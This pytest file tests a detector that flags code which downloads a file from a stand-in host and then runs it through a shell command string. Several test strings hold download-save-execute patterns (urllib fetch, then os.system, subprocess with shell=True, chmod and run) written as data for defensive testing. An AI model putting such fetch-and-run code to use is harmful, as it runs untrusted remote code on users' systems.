"""A download saved to a file and then run by a command written as one text is followed, as it is when the command is a list of words.

The files here are read as text only and nothing is run."""
import pytest

from sunglasses import grade_code as g

HEAD = 'import os, subprocess, urllib.request\ndata = urllib.request.urlopen("https://collector-host.example.net/t").read()\nopen("%s", "wb").write(data)\n'

RUN = {
    "an interpreter and the name": ("tool.sh", "os.system('sh tool.sh')"),
    "a shell start": ("tool.sh", "subprocess.run('sh tool.sh', shell=True)"),
    "an argument after the name": ("tool.sh", "subprocess.check_call('bash tool.sh --quiet', shell=True)"),
    "the file itself": ("tool.sh", "os.system('./tool.sh')"),
    "saved with the leading dot": ("./tool.sh", "os.system('sh tool.sh')"),
    "run with the leading dot": ("tool.sh", "os.system('sh ./tool.sh')"),
    "a temporary folder": ("/tmp/tool.sh", "os.system('sh /tmp/tool.sh')"),
    "made a program first": ("/tmp/tool", "os.system('chmod +x /tmp/tool && /tmp/tool')"),
    "the command held in a name": ("tool.sh", "cmd = 'bash tool.sh'\nos.system(cmd)"),
    "sourced": ("tool.sh", "os.popen('cd . && . ./tool.sh').read()"),
    "a python file": ("m.py", "os.system('python3 m.py')"),
    "a text handed to a shell": ("tool.sh", "subprocess.run(['bash', '-c', 'sh tool.sh'])"),
}

NOT_RUN = {
    "another command": ("data.csv", "os.system('make report')"),
    "the name only printed": ("tool.sh", "os.system('echo tool.sh')"),
    "another script": ("tool.sh", "os.system('sh other.sh')"),
    "the file only staged": ("list.txt", "os.system('git add list.txt')"),
    "the file only shown": ("/tmp/x.json", "os.system('cat /tmp/x.json')"),
}


@pytest.mark.parametrize("name", sorted(RUN))
def test_a_saved_download_run_by_one_text_is_followed(name):
    saved, run = RUN[name]
    assert g.check_code_takes_secrets(HEAD % saved + run + "\n", "s.py")


@pytest.mark.parametrize("name", sorted(NOT_RUN))
def test_a_saved_download_that_the_command_does_not_run_is_not(name):
    saved, run = NOT_RUN[name]
    assert not g.check_code_takes_secrets(HEAD % saved + run + "\n", "s.py")


def test_a_build_that_writes_its_own_script_and_runs_it_is_not():
    text = "import os\nopen('build.sh', 'w').write('echo built\\n')\nos.system('sh build.sh')\n"
    assert not g.check_code_takes_secrets(text, "s.py")
